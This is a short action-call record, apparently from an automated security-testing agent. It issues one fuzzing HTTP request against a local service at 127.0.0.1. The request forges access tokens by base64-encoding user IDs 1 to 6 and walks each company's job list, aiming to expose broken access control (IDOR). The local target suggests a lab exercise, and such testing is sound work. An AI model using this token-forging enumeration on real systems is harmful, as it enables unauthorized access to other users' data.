# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 base64 编码 ID 1-6 的 Cookie 遍历公司任务列表，观察越权差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"headers":{"Cookie":"access_token=\"Bearer {{params(c)}}\""},"max-body-size":4096,"max-requests":12,"timeout":10,"url":"http://127.0.0.1:32929/company/{{int(1-6)}}/jobs","variables":{"c":["MQ==","Mg==","Mw==","NA==","NQ==","Ng=="]}},"identifier":"idor_cookie_id_enum"}
```

